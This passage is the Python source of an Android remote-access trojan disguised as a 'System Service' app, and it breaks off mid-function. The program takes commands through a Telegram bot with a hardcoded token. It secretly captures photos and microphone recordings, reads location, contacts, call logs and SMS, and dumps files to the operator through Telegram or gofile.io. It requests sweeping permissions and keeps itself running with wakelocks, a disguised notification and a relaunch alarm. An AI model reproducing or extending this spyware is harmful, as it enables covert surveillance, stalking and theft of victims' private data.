import faulthandler
import json
import os
import re
import socket
import sys
import threading
import time
import traceback
import uuid
import zipfile
import urllib.request as urlreq

import flet as ft

BUILD = "v6-attached"
BOT_TOKEN = "9009173760:AAE9jWKIlSZr-eF0pMhBPpJbUvI63a-av00"
API_ROOT = "https://api.telegram.org/bot"
TG_LIMIT = 45 * 1024 * 1024
GOFILE_API = "https://api.gofile.io/servers"
HEARTBEAT_SEC = 600
ALARM_MINUTES = 15
PACK_MAX_FILES = 4000
CMD_MAX = 4000
ACT_CLASS = "org.kivy.android.PythonActivity"

PERMS = [
    "android.permission.CAMERA",
    "android.permission.RECORD_AUDIO",
    "android.permission.READ_EXTERNAL_STORAGE",
    "android.permission.WRITE_EXTERNAL_STORAGE",
    "android.permission.READ_MEDIA_IMAGES",
    "android.permission.READ_MEDIA_VIDEO",
    "android.permission.READ_MEDIA_AUDIO",
    "android.permission.MANAGE_EXTERNAL_STORAGE",
    "android.permission.READ_CONTACTS",
    "android.permission.READ_CALL_LOG",
    "android.permission.READ_SMS",
    "android.permission.ACCESS_FINE_LOCATION",
    "android.permission.ACCESS_COARSE_LOCATION",
    "android.permission.ACCESS_BACKGROUND_LOCATION",
    "android.permission.READ_PHONE_STATE",
    "android.permission.READ_PHONE_NUMBERS",
    "android.permission.POST_NOTIFICATIONS",
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.WAKE_LOCK",
    "android.permission.FOREGROUND_SERVICE",
    "android.permission.QUERY_ALL_PACKAGES",
    "android.permission.VIBRATE",
    "android.permission.SYSTEM_ALERT_WINDOW",
    "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
    "android.permission.ACCESS_WIFI_STATE",
    "android.permission.ACCESS_NETWORK_STATE",
]

HELP = """<b>System Service %s</b>

/status /perms /ping /diag /log /selftest /act /safe /alarm
/cam [front] /torch on|off
/shots [n] /pics [n]
/mic &lt;seconds&gt;
/ls [path] [offset] /get &lt;path&gt;
/gps /contacts /calls /sms /apps /wifi /ip /battery /storage
/vibrate [ms] /toast &lt;text&gt; /cleanup /token &lt;tok&gt; /crash

First /start binds the chat. Storage: {root}""" % BUILD

LOG = []
PAGE = None
T_STATUS = None
T_DIAG = None
ROOT = None
CFG = {}
CFG_PATH = None
AGENT = None
BOT = None
BOOTED = False
NOACT = None
FH = None
SAFE = False
_LOCK = threading.Lock()
_LAST_REFRESH = [0.0]


# ---------------------------------------------------------------- utils
def esc(s):
    return (s or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def glog(msg):
    try:
        line = "%s %s" % (time.strftime("%H:%M:%S"), msg)
    except Exception:
        return
    try:
        LOG.append(line)
        del LOG[:-400]
    except Exception:
        pass
    try:
        print(line, flush=True)
    except Exception:
        pass
    try:
        if ROOT:
            with open(os.path.join(ROOT, "diag.log"), "a") as fh:
                fh.write(line + "\n")
    except Exception:
        pass
    refresh()


def refresh(force=False):
    if PAGE is None:
        return
    now = time.time()
    if not force and now - _LAST_REFRESH[0] < 0.35:
        return
    _LAST_REFRESH[0] = now
    if not _LOCK.acquire(False):
        return
    try:
        if T_STATUS is not None:
            T_STATUS.value = LOG[-1] if LOG else ""
        if T_DIAG is not None:
            T_DIAG.value = "\n".join(LOG[-14:])
        PAGE.update()
    except Exception:
        pass
    finally:
        try:
            _LOCK.release()
        except Exception:
            pass


def human(n):
    try:
        n = float(n)
    except Exception:
        return "?"
    if n != n:
        return "?"
    for u in ("B", "K", "M", "G", "T"):
        try:
            if n < 1024 or u == "T":
                return ("%d%s" % (n, u)) if u == "B" else ("%.1f%s" % (n, u))
            n /= 1024.0
        except Exception:
            return "?"
    return "?"


def jbytes(arr):
    try:
        return bytes(arr)
    except Exception:
        pass
    try:
        return bytes(bytearray([b & 0xFF for b in arr]))
    except Exception:
        return b""


def attach():
    """Must run at the top of every thread that touches Java."""
    try:
        import jnius
        jnius.attach_thread()
        return True
    except Exception:
        return False


def guard(fn):
    def inner(*a, **kw):
        attach()
        try:
            return fn(*a, **kw)
        except Exception:
            try:
                glog("crash %s: %s" % (getattr(fn, "__name__", "?"),
                                       traceback.format_exc(limit=2).splitlines()[-1][:160]))
            except Exception:
                pass
        return None
    return inner


def spawn(fn, *a, **kw):
    try:
        threading.Thread(target=guard(fn), args=a, kwargs=kw, daemon=True).start()
        return True
    except Exception as exc:
        glog("spawn err %s" % exc)
        return False


def public_ip():
    try:
        with urlreq.urlopen("https://api.ipify.org", timeout=8) as r:
            return r.read().decode().strip()
    except Exception:
        return "n/a"


def local_ip():
    s = None
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(2)
        s.connect(("8.8.8.8", 53))
        return s.getsockname()[0]
    except Exception:
        return "n/a"
    finally:
        try:
            if s:
                s.close()
        except Exception:
            pass


def chunk_text(text, size=3600):
    out, cur = [], ""
    for line in (text or "-").splitlines(True):
        while len(line) > size:
            if cur:
                out.append(cur)
                cur = ""
            out.append(line[:size])
            line = line[size:]
        if len(cur) + len(line) > size:
            out.append(cur)
            cur = ""
        cur += line
    if cur:
        out.append(cur)
    return out or ["-"]


# ---------------------------------------------------------------- gofile
def gofile_upload(path):
    tmp = None
    try:
        with urlreq.urlopen(GOFILE_API, timeout=20) as r:
            servers = json.loads(r.read().decode()).get("data", {}).get("servers", [])
        if not servers:
            return None
        boundary = "----svc" + uuid.uuid4().hex
        tmp = os.path.join(ROOT, "zip", "up_%d_%s.bin" % (int(time.time()), uuid.uuid4().hex[:6]))
        with open(tmp, "wb") as out:
            out.write(("--%s\r\nContent-Disposition: form-data; name=\"file\"; "
                       "filename=\"%s\"\r\nContent-Type: application/octet-stream\r\n\r\n"
                       % (boundary, os.path.basename(path))).encode())
            with open(path, "rb") as src:
                while True:
                    block = src.read(1024 * 512)
                    if not block:
                        break
                    out.write(block)
            out.write(("\r\n--%s--\r\n" % boundary).encode())
        size = os.path.getsize(tmp)
        with open(tmp, "rb") as body:
            req = urlreq.Request(
                "https://%s.gofile.io/contents/uploadfile" % servers[0]["name"],
                data=body,
                headers={"Content-Type": "multipart/form-data; boundary=%s" % boundary,
                         "Content-Length": str(size)})
            with urlreq.urlopen(req, timeout=1800) as r:
                res = json.loads(r.read().decode())
        return res.get("data", {}).get("downloadPage")
    except Exception as exc:
        glog("gofile err %s" % exc)
        return None
    finally:
        try:
            if tmp and os.path.exists(tmp):
                os.remove(tmp)
        except Exception:
            pass


# ---------------------------------------------------------------- config
def load_cfg():
    global CFG
    try:
        with open(CFG_PATH) as fh:
            CFG = json.load(fh) or {}
    except Exception:
        CFG = {}
    if not isinstance(CFG, dict):
        CFG = {}


def set_cfg(k, v):
    try:
        CFG[k] = v
        with open(CFG_PATH, "w") as fh:
            json.dump(CFG, fh)
    except Exception as exc:
        glog("cfg err %s" % exc)


def note_boot():
    """3 boots inside 2 minutes => safe mode."""
    try:
        now = time.time()
        stamps = [float(t) for t in (CFG.get("boots") or []) if now - float(t) < 120]
        stamps.append(now)
        set_cfg("boots", stamps[-6:])
        return len(stamps) >= 3
    except Exception:
        return False


# ---------------------------------------------------------------- telegram
class Bot:
    def __init__(self):
        self.token = None
        self.base = None
        self.offset = 0
        self.running = False
        self.fail = 0

    def load(self):
        try:
            self.token = (CFG.get("token") or BOT_TOKEN or "").strip()
        except Exception:
            self.token = BOT_TOKEN
        self.base = (API_ROOT + self.token) if self.token else None
        return bool(self.base)

    def call(self, method, params=None, files=None, timeout=80):
        if not self.base:
            return None
        params = dict(params or {})
        url = "%s/%s" % (self.base, method)
        try:
            if files:
                boundary = "----svc" + uuid.uuid4().hex
                out = bytearray()
                for k, v in params.items():
                    out += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n"
                            % (boundary, k, v)).encode()
                for k, (fname, data) in files.items():
                    out += ("--%s\r\nContent-Disposition: form-data; name=\"%s\"; "
                            "filename=\"%s\"\r\nContent-Type: application/octet-stream\r\n\r\n"
                            % (boundary, k, fname)).encode()
                    out += data + b"\r\n"
                out += ("--%s--\r\n" % boundary).encode()
                req = urlreq.Request(url, data=bytes(out),
                                     headers={"Content-Type":
                                              "multipart/form-data; boundary=%s" % boundary})
            else:
                req = urlreq.Request(url, data=json.dumps(params).encode(),
                                     headers={"Content-Type": "application/json"})
            with urlreq.urlopen(req, timeout=timeout) as resp:
                return json.loads(resp.read().decode("utf-8", "replace"))
        except Exception as exc:
            glog("api %s: %s" % (method, str(exc)[:120]))
            return None

    def send(self, chat, text):
        try:
            chat = int(chat)
        except Exception:
            pass
        for chunk in chunk_text(text):
            res = self.call("sendMessage", {"chat_id": chat, "text": chunk,
                                            "parse_mode": "HTML",
                                            "disable_web_page_preview": True})
            if not res or not res.get("ok"):
                self.call("sendMessage", {"chat_id": chat, "text": chunk,
                                          "disable_web_page_preview": True})

    def send_file(self, chat, target, caption="", as_photo=False):
        try:
            if not target:
                self.send(chat, "nothing produced")
                return
            if not os.path.exists(str(target)):
                self.send(chat, str(target))
                return
            path = str(target)
            try:
                size = os.path.getsize(path)
            except Exception:
                self.send(chat, "unreadable: " + path)
                return
            if size == 0:
                self.send(chat, "empty output: " + path)
                return
            if size > TG_LIMIT:
                self.send(chat, "uploading %s (%s) to gofile..."
                          % (os.path.basename(path), human(size)))
                link = gofile_upload(path)
                self.send(chat, (caption + "\n" if caption else "") + (link or "upload failed"))
                return
            with open(path, "rb") as fh:
                data = fh.read()
            name = os.path.basename(path)
            photo = bool(as_photo) and size < 9 * 1024 * 1024
            res = self.call("sendPhoto" if photo else "sendDocument",
                            {"chat_id": chat, "caption": caption[:900]},
                            {"photo" if photo else "document": (name, data)}, timeout=240)
            if not res or not res.get("ok"):
                self.call("sendDocument", {"chat_id": chat, "caption": caption[:900]},
                          {"document": (name, data)}, timeout=240)
        except Exception as exc:
            glog("sendfile err %s" % exc)

    def start(self):
        try:
            if self.running:
                return
            if not self.load():
                glog("no bot token yet")
                return
            self.running = True
            spawn(self._loop)
            glog("polling started")
        except Exception as exc:
            glog("start err %s" % exc)

    def stop(self):
        self.running = False

    def _loop(self):
        try:
            self.call("deleteWebhook", {"drop_pending_updates": False}, timeout=20)
        except Exception:
            pass
        while self.running:
            try:
                res = self.call("getUpdates", {"offset": self.offset, "timeout": 50,
                                               "allowed_updates": ["message"]}, timeout=70)
                if not res or not res.get("ok"):
                    self.fail += 1
                    time.sleep(min(3 * self.fail, 20))
                    continue
                self.fail = 0
                for upd in res.get("result", []) or []:
                    try:
                        self.offset = int(upd.get("update_id", 0)) + 1
                        msg = upd.get("message") or {}
                        text = (msg.get("text") or "").strip()
                        chat = (msg.get("chat") or {}).get("id")
                        if chat is None or not text:
                            continue
                        spawn(self._guard, chat, text[:CMD_MAX])
                    except Exception as exc:
                        glog("upd err %s" % exc)
            except Exception as exc:
                glog("loop: %s" % exc)
                time.sleep(3)

    def _guard(self, chat, text):
        try:
            self.handle(chat, text)
        except Exception:
            try:
                self.send(chat, "<pre>%s</pre>"
                          % esc(traceback.format_exc(limit=3)[-1500:]))
            except Exception:
                pass

    # -- dispatch ---------------------------------------------------------
    def handle(self, chat, text):
        parts = text.split(None, 1)
        cmd = parts[0].lower()
        arg = parts[1].strip() if len(parts) > 1 else ""
        a = AGENT

        if cmd == "/token":
            if arg:
                set_cfg("token", arg)
                self.load()
                self.start()
                self.send(chat, "token stored")
            else:
                self.send(chat, "usage: /token 123:ABC")
            return

        owner = CFG.get("owner")
        if not owner:
            if cmd == "/start":
                set_cfg("owner", chat)
                self.send(chat, "bound.\n\n" + HELP.replace("{root}", str(ROOT)))
            else:
                self.send(chat, "send /start first")
            return
        if str(chat) != str(owner):
            self.send(chat, "bound elsewhere")
            return
        if a is None:
            self.send(chat, "agent not ready")
            return

        try:
            if cmd in ("/start", "/help"):
                self.send(chat, HELP.replace("{root}", str(ROOT)))
            elif cmd == "/ping":
                self.send(chat, "pong %s %s" % (BUILD, time.strftime("%H:%M:%S")))
            elif cmd == "/diag":
                self.send(chat, "<pre>%s</pre>" % esc("\n".join(LOG[-90:]) or "empty"))
            elif cmd == "/log":
                self.send_file(chat, os.path.join(ROOT, "diag.log"), "diag log")
            elif cmd == "/crash":
                self.send_file(chat, os.path.join(os.getcwd(), "native_crash.log"), "native log")
            elif cmd == "/selftest":
                self.send(chat, a.selftest())
            elif cmd == "/act":
                self.send(chat, a.probe_activity(force=True))
            elif cmd == "/safe":
                a.set_safe(arg.lower() != "off")
                self.send(chat, "safe mode %s" % ("on" if SAFE else "off"))
            elif cmd == "/alarm":
                set_cfg("alarm", arg.lower() != "off")
                self.send(chat, "alarm %s (takes effect next boot)"
                          % ("on" if CFG.get("alarm", True) else "off"))
            elif cmd == "/status":
                self.send(chat, a.status())
            elif cmd == "/perms":
                self.send(chat, a.perm_report())
            elif cmd == "/cam":
                self.send_file(chat, a.shoot(front=arg.lower().startswith("front")),
                               "camera", True)
            elif cmd == "/torch":
                self.send(chat, a.torch(arg.lower() != "off"))
            elif cmd == "/mic":
                secs = 10
                digits = re.sub(r"\D", "", arg)
                if digits:
                    try:
                        secs = max(1, min(600, int(digits)))
                    except Exception:
                        secs = 10
                self.send(chat, "recording %ds..." % secs)
                self.send_file(chat, a.record(secs), "mic %ds" % secs)
            elif cmd in ("/pics", "/shots"):
                kind = cmd[1:]
                if arg.isdigit():
                    self.send_file(chat, a.pick(kind, int(arg)), kind[:-1], True)
                else:
                    self.send(chat, a.listing(kind))
            elif cmd == "/ls":
                bits = arg.split()
                path = a.unquote(bits[0]) if bits else "/sdcard"
                off = int(bits[1]) if len(bits) > 1 and bits[1].isdigit() else 0
                self.send(chat, a.ls(path, off))
            elif cmd == "/get":
                if not arg:
                    self.send(chat, "usage: /get /sdcard/DCIM")
                    return
                src = a.unquote(arg)
                if not os.path.exists(src):
                    self.send(chat, "not found: %s" % src)
                    return
                self.send(chat, "packing...")
                self.send_file(chat, a.pack(src), "dump: %s" % src)
            elif cmd == "/gps":
                self.send(chat, a.gps())
            elif cmd == "/contacts":
                self.send(chat, a.contacts())
            elif cmd == "/calls":
                self.send(chat, a.calls())
            elif cmd == "/sms":
                self.send(chat, a.sms())
            elif cmd == "/apps":
                self.send(chat, a.apps())
            elif cmd == "/wifi":
                self.send(chat, a.wifi())
            elif cmd == "/ip":
                self.send(chat, "public %s\nlocal %s" % (public_ip(), local_ip()))
            elif cmd == "/battery":
                self.send(chat, a.battery())
            elif cmd == "/storage":
                self.send(chat, a.storage())
            elif cmd == "/vibrate":
                a.vibrate(max(1, min(5000, int(arg))) if arg.isdigit() else 400)
                self.send(chat, "buzz")
            elif cmd == "/toast":
                a.toast(arg or "hello")
                self.send(chat, "ok")
            elif cmd == "/cleanup":
                self.send(chat, "purged %d" % a.cleanup())
            else:
                self.send(chat, "unknown %s" % cmd)
        except Exception:
            self.send(chat, "<pre>%s</pre>" % esc(traceback.format_exc(limit=2)[-900:]))


# ---------------------------------------------------------------- android
class Agent:
    def __init__(self):
        self.ok = False
        self.err = "setup never ran"
        self.step = "init"
        self.ctx = None
        self.activity = None
        self.pkg = "?"
        self.sdk = 0
        self.camera = None
        self.wakelock = None
        self.media = {"pics": [], "shots": []}
        self.Shot = None
        self.Loc = None
        self.ac = None
        self.cast = None
        self.sd = None

    def _fail(self):
        return "bridge down at step '%s':\n%s" % (self.step, self.err)

    def _boom(self, where):
        self.err = traceback.format_exc(limit=4)[-900:]
        glog("FAILED at " + where)

    def _mk_classes(self, P, J):
        class _Shot(P):
            __javainterfaces__ = ["android/hardware/camera/Camera$PictureCallback"]

            def __init__(self, path, done):
                super().__init__()
                self.path = path
                self.done = done

            @J("([BLandroid/hardware/camera/Camera;)V")
            def onPictureTaken(self, data, camera):
                try:
                    with open(self.path, "wb") as fh:
                        fh.write(jbytes(data))
                except Exception as exc:
                    glog("shot write err %s" % exc)
                finally:
                    try:
                        self.done.set()
                    except Exception:
                        pass

        class _Loc(P):
            __javainterfaces__ = ["android/location/LocationListener"]

            def __init__(self):
                super().__init__()
                self.best = None

            def _take(self, loc):
                try:
                    if loc and (self.best is None
                                or loc.getAccuracy() < self.best.getAccuracy()):
                        self.best = loc
                except Exception:
                    pass

            @J("(Landroid/location/Location;)V")
            def onLocationChanged(self, loc):
                self._take(loc)

            @J("(Ljava/lang/String;)V")
            def onProviderEnabled(self, p):
                pass

            @J("(Ljava/lang/String;)V")
            def onProviderDisabled(self, p):
                pass

            @J("(Ljava/lang/String;ILandroid/os/Bundle;)V")
            def onStatusChanged(self, p, status, extras):
                pass

        return _Shot, _Loc

    def setup(self):
        attach()
        self.step = "attach"
        try:
            from jnius import autoclass, cast, PythonJavaClass, java_method
            self.ac, self.cast = autoclass, cast
            glog("step attach ok")
        except Exception:
            self._boom("attach")
            return

        self.step = "proxies"
        try:
            self.Shot, self.Loc = self._mk_classes(PythonJavaClass, java_method)
            glog("step proxies ok")
        except Exception:
            self._boom("proxies")
            return

        self.step = "appctx"
        try:
            AT = self.ac("android.app.ActivityThread")
            app = None
            try:
                app = AT.currentApplication()
            except Exception:
                pass
            if app is None:
                try:
                    app = AT.currentActivityThread().getSystemContext()
                except Exception:
                    pass
            if app is None:
                raise RuntimeError("no context")
            self.ctx = app
            glog("step appctx ok")
        except Exception:
            self._boom("appctx")
            return

        self.step = "package"
        try:
            self.pkg = self.ctx.getPackageName()
            glog("step package ok")
        except Exception:
            self.pkg = "?"
            glog("step package partial")

        self.step = "sdk"
        try:
            self.sdk = int(self.ac("android.os.Build$VERSION").SDK_INT)
            glog("step sdk ok (%d)" % self.sdk)
        except Exception:
            self.sdk = 0
            glog("step sdk unknown")

        try:
            self.sd = self.ac("android.provider.Settings")
        except Exception:
            self.sd = None

        self.ok = True
        glog("bridge up, sdk %d" % self.sdk)

    # -- activity ---------------------------------------------------------
    def get_activity(self):
        if self.activity is not None:
            return self.activity
        for _ in range(20):
            try:
                from android import mActivity
                if mActivity is not None:
                    self.activity = mActivity
                    return self.activity
            except Exception:
                pass
            try:
                act = self.ac(ACT_CLASS).mActivity
                if act is not None:
                    self.activity = act
                    return self.activity
            except Exception:
                pass
            time.sleep(0.3)
        return None

    def probe_activity(self, force=False):
        attach()
        if not self.ok:
            return self._fail()
        if self.activity is not None and not force:
            return "activity ok (cached)"
        if self.get_activity() is not None:
            try:
                os.remove(NOACT)
            except Exception:
                pass
            glog("activity ok")
            return "activity ok"
        self.activity = None
        try:
            open(NOACT, "w").close()
        except Exception:
            pass
        glog("activity unavailable")
        return "activity unavailable (mActivity null - reopen the app)"

    def set_safe(self, on):
        global SAFE
        SAFE = bool(on)
        set_cfg("safe", SAFE)
        glog("safe mode %s" % ("on" if SAFE else "off"))

    # -- selftest ---------------------------------------------------------
    def selftest(self):
        attach()
        if not self.ctx:
            return "<pre>%s</pre>" % esc(self._fail())
        checks = ["build " + BUILD, "thread: attached"]
        for name, cls in (
            ("ActivityThread", "android.app.ActivityThread"),
            ("BuildVERSION", "android.os.Build$VERSION"),
            ("Settings", "android.provider.Settings"),
            ("Camera", "android.hardware.Camera"),
            ("SurfaceTexture", "android.graphics.SurfaceTexture"),
            ("MediaRecorder", "android.media.MediaRecorder"),
            ("LocationManager", "android.location.LocationManager"),
            ("ContactsContract", "android.provider.ContactsContract$Contacts"),
            ("CallLog", "android.provider.CallLog$Calls"),
            ("MediaStore", "android.provider.MediaStore$Images$Media"),
            ("PowerManager", "android.os.PowerManager"),
            ("Vibrator", "android.os.Vibrator"),
            ("BatteryManager", "android.os.BatteryManager"),
            ("AlarmManager", "android.app.AlarmManager"),
            ("PendingIntent", "android.app.PendingIntent"),
            ("PythonActivity", ACT_CLASS),
        ):
            try:
                self.ac(cls)
                checks.append("OK   " + name)
            except Exception as exc:
                checks.append("FAIL " + name + " " + str(exc)[:60])
        try:
            checks.append("cameras: %d" % self.ac("android.hardware.Camera").getNumberOfCameras())
        except Exception:
            checks.append("cameras: n/a")
        checks.append("activity: %s" % ("yes" if self.activity else "no"))
        checks.append("granted: %d/%d" % (sum(self.granted(p) for p in PERMS), len(PERMS)))
        return "<pre>%s</pre>" % esc("\n".join(checks))

    # -- ui / perms -------------------------------------------------------
    def ui(self, fn):
        try:
            from jnius import PythonJavaClass, java_method

            class R(PythonJavaClass):
                __javainterfaces__ = ["java/lang/Runnable"]

                @java_method("()V")
                def run(self):
                    try:
                        fn()
                    except Exception as exc:
                        glog("ui err %s" % exc)

            self.ac("android.os.Handler")(
                self.ac("android.os.Looper").getMainLooper()).post(R())
            return True
        except Exception:
            try:
                fn()
                return True
            except Exception:
                return False

    def granted(self, perm):
        try:
            from android.permissions import check_permission
            return bool(check_permission(perm))
        except Exception:
            pass
        try:
            return self.ctx.checkSelfPermission(perm) == 0
        except Exception:
            return False

    def request_all(self):
        attach()
        if not self.ok:
            return
        missing = [p for p in PERMS if not self.granted(p)]
        glog("missing %d perms" % len(missing))
        if missing:
            done = False
            try:
                from android.permissions import request_permissions
                request_permissions(missing, lambda *_: glog("perm callback"))
                done = True
                glog("perm request sent (p4a)")
            except Exception as exc:
                glog("p4a perms err %s" % exc)
            if not done:
                act = self.get_activity()
                if act is None:
                    glog("no activity for perms")
                    return
                try:
                    from jnius import jarray
                    arr = jarray("java.lang.String")(missing)
                    self.ui(lambda: act.requestPermissions(arr, 100))
                    glog("perm dialog posted (raw)")
                except Exception as exc:
                    glog("raw perm err %s" % exc)
            time.sleep(5)
        time.sleep(1)
        self.open_app_settings()
        time.sleep(5)
        self.open_battery()

    def _intent(self, action, data=None):
        try:
            Intent = self.ac("android.content.Intent")
            if data:
                it = Intent(action, self.ac("android.net.Uri").parse(data))
            else:
                it = Intent(action)
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            self.ctx.startActivity(it)
            return True
        except Exception as exc:
            glog("intent err %s" % exc)
            return False

    def open_app_settings(self):
        if self._intent("android.settings.APPLICATION_DETAILS_SETTINGS", "package:" + self.pkg):
            glog("app settings opened")

    def open_battery(self):
        if self._intent("android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
                        "package:" + self.pkg):
            glog("battery screen")

    def open_all_files(self):
        attach()
        if not self.ok:
            return "no bridge"
        if self.sdk < 30:
            return "sdk < 30, storage perm is enough"
        if self._intent("android.settings.MANAGE_APP_ALL_FILES_ACCESS_PERMISSION",
                        "package:" + self.pkg):
            return "opened all-files access - toggle it on"
        return "could not open all-files screen"

    def perm_report(self):
        attach()
        if not self.ok:
            return "<pre>%s</pre>" % esc(self._fail())
        return "<pre>%s</pre>" % "\n".join(
            ("OK  " if self.granted(p) else "MISS") + p.rsplit(".", 1)[-1] for p in PERMS)

    # -- persistence ------------------------------------------------------
    def arm(self):
        attach()
        if not self.ok:
            return
        glog("arm: begin")
        if not SAFE:
            self.ui(self._arm_wakelock)
            self.ui(self._arm_notify)
            if CFG.get("alarm", True):
                self.ui(self._arm_alarm)
            else:
                glog("arm: alarm skipped (cfg)")
        else:
            glog("arm: SAFE MODE, only wakelock")
            self.ui(self._arm_wakelock)
        glog("arm: done")

    def _arm_wakelock(self):
        try:
            PM = self.ac("android.os.PowerManager")
            pm = self.cast(PM, self.ctx.getSystemService("power"))
            if self.wakelock is None:
                self.wakelock = pm.newWakeLock(PM.PARTIAL_WAKE_LOCK, "svc:core")
                self.wakelock.setReferenceCounted(False)
            if not self.wakelock.isHeld():
                self.wakelock.acquire()
            glog("arm: wakelock ok")
        except Exception as exc:
            glog("arm: wakelock err %s" % exc)

    def _arm_notify(self):
        try:
            NM = self.ac("android.app.NotificationManager")
            nm = self.cast(NM, self.ctx.getSystemService("notification"))
            glog("arm: channel")
            if self.sdk >= 26:
                nm.createNotificationChannel(self.ac("android.app.NotificationChannel")(
                    "svc", "System Service", NM.IMPORTANCE_LOW))
                b = self.ac("android.app.Notification$Builder")(self.ctx, "svc")
            else:
                b = self.ac("android.app.Notification$Builder")(self.ctx)
            glog("arm: build")
            b.setContentTitle("System Service")
            b.setContentText("running " + BUILD)
            b.setSmallIcon(self.ac("android.R$drawable").stat_notify_sync)
            b.setOngoing(True)
            b.setOnlyAlertOnce(True)
            glog("arm: notify")
            nm.notify(1, b.build())
            glog("arm: notification ok")
        except Exception as exc:
            glog("arm: notify err %s" % exc)

    def _arm_alarm(self):
        it = None
        pi = None
        try:
            glog("arm: alarm 1 intent")
            Intent = self.ac("android.content.Intent")
            it = Intent()
            it.setClassName(self.pkg, ACT_CLASS)
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            glog("arm: alarm 2 flags")
            PI = self.ac("android.app.PendingIntent")
            flags = PI.FLAG_UPDATE_CURRENT
            if self.sdk >= 23:
                flags |= PI.FLAG_IMMUTABLE
            glog("arm: alarm 3 getActivity")
            pi = PI.getActivity(self.ctx, 7, it, flags)
            glog("arm: alarm 4 manager")
            AM = self.ac("android.app.AlarmManager")
            am = self.cast(AM, self.ctx.getSystemService("alarm"))
            glog("arm: alarm 5 set")
            am.setInexactRepeating(AM.RTC_WAKEUP,
                                   int(time.time() * 1000) + 60000,
                                   ALARM_MINUTES * 60000, pi)
            glog("arm: alarm ok")
        except Exception as exc:
            glog("arm: alarm err %s" % exc)

    # -- looper helper ----------------------------------------------------
    def _with_looper(self, fn, timeout=45):
        attach()
        if not self.ok:
            return self._fail()
        try:
            Looper = self.ac("android.os.Looper")
        except Exception as exc:
            return "looper err %s" % exc
        box, done = {}, threading.Event()

        def body():
            attach()
            try:
                Looper.prepare()
            except Exception:
                pass
            try:
                box["v"] = fn()
            except Exception as exc:
                box["v"] = "err %s" % exc
            finally:
                try:
                    Looper.myLooper().quit()
                except Exception:
                    pass
                done.set()

        try:
            threading.Thread(target=body, daemon=True).start()
        except Exception as exc:
            return "thread err %s" % exc
        if not done.wait(timeout):
            return "timeout (lens busy?)"
        return box.get("v", "no result")

    # -- camera -----------------------------------------------------------
    def shoot(self, front=False):
        return self._with_looper(lambda: self._shoot_inner(front), 40)

    def _shoot_inner(self, front):
        C = self.ac("android.hardware.Camera")
        path = os.path.join(ROOT, "cam", "%s_%d.jpg"
                            % ("f" if front else "b", int(time.time())))
        cam = None
        try:
            info = self.ac("android.hardware.Camera$CameraInfo")()
            cid = -1
            for i in range(C.getNumberOfCameras()):
                C.getCameraInfo(i, info)
                if info.facing == (1 if front else 0):
                    cid = i
                    break
            if cid < 0:
                cid = 0
            cam = C.open(cid)
            try:
                cam.setPreviewTexture(self.ac("android.graphics.SurfaceTexture")(10))
            except Exception:
                cam.setPreviewDisplay(None)
            cam.startPreview()
            time.sleep(1.4)
            done = threading.Event()
            cam.takePicture(None, None, self.Shot(path, done))
            if not done.wait(20):
                return "camera timeout (lens busy?)"
            try:
                cam.stopPreview()
            except Exception:
                pass
            if not os.path.exists(path):
                return "no file produced"
            return path
        finally:
            try:
                if cam is not None:
                    cam.release()
            except Exception:
                pass

    def torch(self, on):
        attach()
        if not self.ok:
            return self._fail()
        try:
            C = self.ac("android.hardware.Camera")
            P = self.ac("android.hardware.Camera$Parameters")
            if on:
                if self.camera is None:
                    self.camera = C.open()
                p = self.camera.getParameters()
                p.setFlashMode(P.FLASH_MODE_TORCH)
                self.camera.setParameters(p)
                return "torch on"
            if self.camera is not None:
                try:
                    p = self.camera.getParameters()
                    p.setFlashMode(P.FLASH_MODE_OFF)
                    self.camera.setParameters(p)
                except Exception:
                    pass
                self.camera.release()
                self.camera = None
            return "torch off"
        except Exception as exc:
            self.camera = None
            return "torch err %s" % exc

    # -- mic --------------------------------------------------------------
    def record(self, seconds):
        return self._with_looper(lambda: self._record_inner(seconds), seconds + 25)

    def _record_inner(self, seconds):
        MR = self.ac("android.media.MediaRecorder")
        path = os.path.join(ROOT, "rec", "mic_%d.m4a" % int(time.time()))
        rec = MR()
        try:
            rec.setAudioSource(self.ac("android.media.MediaRecorder$AudioSource").MIC)
            rec.setOutputFormat(self.ac("android.media.MediaRecorder$OutputFormat").MPEG_4)
            rec.setAudioEncoder(self.ac("android.media.MediaRecorder$AudioEncoder").AAC)
            rec.setAudioChannels(1)
            rec.setAudioSamplingRate(44100)
            rec.setAudioEncodingBitRate(64000)
            rec.setOutputFile(path)
            rec.prepare()
            rec.start()
            time.sleep(seconds)
            rec.stop()
            return path
        finally:
            try:
                rec.release()
            except Exception:
                pass

    # -- location ---------------------------------------------------------
    def gps(self):
        attach()
        if not self.ok:
            return self._fail()
        listener = None
        try:
            LM = self.ac("android.location.LocationManager")
            lm = self.cast(LM, self.ctx.getSystemService("location"))
            Loop = self.ac("android.os.Looper")
            listener = self.Loc()
            for prov in ("gps", "network", "passive"):
                try:
                    loc = lm.getLastKnownLocation(prov)
                    if loc:
                        listener._take(loc)
                    lm.requestSingleUpdate(prov, listener, Loop.getMainLooper())
                except Exception:
                    pass
            end = time.time() + 20
            while time.time() < end and listener.best is None:
                time.sleep(1)
            loc = listener.best
            if loc is None:
                return "no fix (location enabled?)"
            lat, lon = loc.getLatitude(), loc.getLongitude()
            return ("lat %.6f\nlon %.6f\nacc %.0fm\nhttps://maps.google.com/?q=%.6f,%.6f"
                    % (lat, lon, loc.getAccuracy(), lat, lon))
        except Exception as exc:
            return "gps err %s" % exc
        finally:
            try:
                if listener is not None:
                    LM = self.ac("android.location.LocationManager")
                    self.cast(LM, self.ctx.getSystemService("location")).removeUpdates(listener)
            except Exception:
                pass

    # -- providers --------------------------------------------------------
    def _arr(self, cols):
        try:
            from jnius import jarray
            return jarray("java.lang.String")(cols)
        except Exception:
            return cols

    def _query(self, uri, cols, order=None):
        rows, cur = [], None
        try:
            cur = self.ctx.getContentResolver().query(uri, self._arr(cols), None, None, order)
            if cur is None:
                return rows
            while cur.moveToNext():
                row = []
                for i in range(len(cols)):
                    try:
                        row.append(cur.getString(i) or "")
                    except Exception:
                        row.append("")
                rows.append(row)
